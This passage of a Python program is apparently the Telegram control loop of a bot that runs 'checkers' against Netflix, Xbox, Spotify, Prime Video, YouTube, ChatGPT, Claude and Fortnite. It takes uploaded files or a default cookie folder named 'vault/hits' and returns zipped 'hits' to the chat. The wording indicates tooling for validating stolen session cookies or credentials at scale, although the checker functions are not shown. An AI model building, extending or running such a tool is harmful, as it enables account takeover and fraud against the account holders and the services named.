    "2": ("Xbox", run_xbox_cli_checker),
    "3": ("Netflix", run_netflix_cli_checker),
    "4": ("Claude", run_claude_cli_checker),
    "5": ("Spotify", run_spotify_cli_checker),
    "6": ("Prime Video", run_prime_cli_checker),
    "7": ("YouTube", run_youtube_cli_checker),
    "8": ("ChatGPT", run_chatgpt_cli_checker),
    "fortnite": ("Fortnite", run_fortnite_cli_checker),
    "xbox": ("Xbox", run_xbox_cli_checker),
    "netflix": ("Netflix", run_netflix_cli_checker),
    "claude": ("Claude", run_claude_cli_checker),
    "spotify": ("Spotify", run_spotify_cli_checker),
    "prime": ("Prime Video", run_prime_cli_checker),
    "youtube": ("YouTube", run_youtube_cli_checker),
    "chatgpt": ("ChatGPT", run_chatgpt_cli_checker),
}


def _download_telegram_document(token: str, file_id: str, dest_file: Path) -> bool:
    info = _tg_call(token, "getFile", {"file_id": file_id}, timeout=12)
    file_path = ((info.get("result") or {}).get("file_path") or "").strip()
    if not file_path:
        return False
    url = f"https://api.telegram.org/file/bot{token}/{file_path}"
    try:
        r = get_http_session().get(url, timeout=30)
        if not r.ok:
            return False
        dest_file.parent.mkdir(parents=True, exist_ok=True)
        dest_file.write_bytes(r.content)
        return True
    except Exception:
        return False


def _start_checker_job(service_key: str, source_path: str, chat_id: str, token: str, cfg: dict) -> None:
    global _ACTIVE_JOB
    label, runner = CHECKER_DISPATCH[service_key]
    with _JOB_LOCK:
        if _ACTIVE_JOB is not None:
            _tg_call(token, "sendMessage", {"chat_id": chat_id, "text": f"⏳ Already running {_ACTIVE_JOB}. Try again in a moment."})
            return
        _ACTIVE_JOB = label

    _tg_call(token, "sendMessage", {"chat_id": chat_id, "text": f"▶ Running {label} on {source_path}..."})

    def _job():
        global _ACTIVE_JOB
        try:
            fast_cfg = dict(cfg)
            fast_cfg["threads"] = min(int(cfg.get("threads", 32)), 48)
            zip_out = runner(source_path, fast_cfg, target_chat_id=chat_id)
            if zip_out and zip_out.exists():
                _tg_call(token, "sendMessage", {"chat_id": chat_id, "text": f"✅ {label} done -> {zip_out.name}"})
            else:
                _tg_call(token, "sendMessage", {"chat_id": chat_id, "text": f"ℹ️ {label} done — 0 hits."})
        finally:
            if source_path.startswith(str(get_results_root() / ".inbox")):
                shutil.rmtree(Path(source_path).parent, ignore_errors=True)
            with _JOB_LOCK:
                _ACTIVE_JOB = None

    threading.Thread(target=_job, daemon=True).start()


def _handle_telegram_message(msg: dict, token: str, cfg: dict) -> None:
    chat_id = str((msg.get("chat") or {}).get("id", ""))
    if not chat_id:
        return
    text = str(msg.get("text") or "").strip()
    caption = str(msg.get("caption") or "").strip()
    doc = msg.get("document")

    if text.startswith("/"):
        cmd = text.split()[0].lower().lstrip("/")
        if "@" in cmd:
            cmd = cmd.split("@", 1)[0]
        if cmd == "start":
            _tg_call(token, "sendMessage", {"chat_id": chat_id, "text": "⚡ Send a .zip or single.txt file to check, or pick /netflix, /xbox, /spotify, /prime, /youtube, /chatgpt, /claude, /fortnite."})
            return
        if cmd == "status":
            t0 = time.monotonic()
            _tg_call(token, "getMe", timeout=5)
            ping_ms = int((time.monotonic() - t0) * 1000)
            with _JOB_LOCK:
                busy = _ACTIVE_JOB or "idle"
            _tg_call(token, "sendMessage", {"chat_id": chat_id, "text": f"Region: singapore | Plan: 1 CPU / 2 GB RAM | Job: {busy} | RTT: {ping_ms}ms"})
            return
        if cmd in CHECKER_DISPATCH:
            with _CHAT_SERVICE_LOCK:
                _CHAT_LAST_SERVICE[chat_id] = cmd
            source_dir = os.environ.get("COOKIE_SOURCE", "/var/data/vault/hits")
            _start_checker_job(cmd, source_dir, chat_id, token, cfg)
            return

    if isinstance(doc, dict) and doc.get("file_id"):
        file_name = Path(str(doc.get("file_name") or "upload.txt")).name
        ext = Path(file_name).suffix.lower()
        if ext not in (".zip", ".txt", ".json"):
            _tg_call(token, "sendMessage", {"chat_id": chat_id, "text": f"⚠️ Unsupported file ({file_name}). Send .zip, .txt, or .json."})
            return

        inbox_dir = get_results_root() / ".inbox" / f"{chat_id}_{int(time.time() * 1000)}"
        local_file = inbox_dir / file_name
        if not _download_telegram_document(token, str(doc["file_id"]), local_file):
            _tg_call(token, "sendMessage", {"chat_id": chat_id, "text": f"❌ Failed to download {file_name}."})
            return

        chosen = "netflix"
        cap_cmd = caption.split()[0].lower().lstrip("/") if caption.startswith("/") else caption.lower().strip()
        if cap_cmd in CHECKER_DISPATCH:
            chosen = cap_cmd
        else:
            with _CHAT_SERVICE_LOCK:
                chosen = _CHAT_LAST_SERVICE.get(chat_id, "netflix")

        _start_checker_job(chosen, str(local_file), chat_id, token, cfg)


def poll_telegram_commands(cfg: dict, stop_event: threading.Event) -> None:
    token, allowed_chat = _resolve_tg_credentials(cfg)
    if not token:
        return

    _tg_call(token, "deleteWebhook", {"drop_pending_updates": False}, timeout=8)
    offset = 0
    conflict_backoff = 3.0

    while not stop_event.is_set():
        data = _tg_call(
            token,
            "getUpdates",
            {"offset": offset, "timeout": 25, "allowed_updates": ["message"]},
            timeout=35,
        )
        if isinstance(data, dict) and data.get("conflict"):
            time.sleep(conflict_backoff)
            conflict_backoff = min(conflict_backoff * 1.5, 20.0)
            continue
        conflict_backoff = 3.0

        updates = data.get("result") if isinstance(data, dict) else None
        if not isinstance(updates, list):
            time.sleep(1.0)
            continue

        for upd in updates:
            upd_id = upd.get("update_id")
            if isinstance(upd_id, int):
                offset = upd_id + 1
            msg = upd.get("message")
            if not isinstance(msg, dict):
                continue
            chat_id = str((msg.get("chat") or {}).get("id", ""))
            if allowed_chat and chat_id != str(allowed_chat):
                continue
            threading.Thread(target=_handle_telegram_message, args=(msg, token, cfg), daemon=True).start()


def _start_render_health_server() -> None:
    port = int(os.environ.get("PORT", "10000"))
    region = os.environ.get("RENDER_REGION", "singapore")
    plan = os.environ.get("RENDER_COMPUTE_PLAN", "1c-2g")

    class HealthHandler(BaseHTTPRequestHandler):
        def do_GET(self):
            with _JOB_LOCK:
                active = _ACTIVE_JOB
            body = json.dumps({
                "status": "ok",
                "region": region,
                "plan": plan,
                "active_job": active,
                "services": 8,
                "output": "zip_only",
            }).encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, format, *args):
            return

    server = ThreadingHTTPServer(("0.0.0.0", port), HealthHandler)
    threading.Thread(target=server.serve_forever, daemon=True).start()


def main() -> None:
    _enable_vt_mode()
    _start_render_health_server()
    cfg = load_config()
    stop_event = threading.Event()

    threading.Thread(target=setup_telegram_bot_commands_and_welcome, args=(cfg,), daemon=True).start()
    threading.Thread(target=poll_telegram_commands, args=(cfg, stop_event), daemon=True).start()

    region = os.environ.get("RENDER_REGION", "singapore")
    print(f"[Render] Region={region} Plan=1c-2g Services=8 Output=ZIP-ONLY", flush=True)

    saved_key = str(cfg.get("saved_key", "")).strip()
    if saved_key:
        ok, days, msg = verify_key_with_github(saved_key, already_saved=True)
        print(f"[Auth] {msg} ({days}d)" if ok else f"[Auth] {msg}", flush=True)

    try:
        while True:
            time.sleep(60)
    except KeyboardInterrupt:
        stop_event.set()


if __name__ == "__main__":
    main()
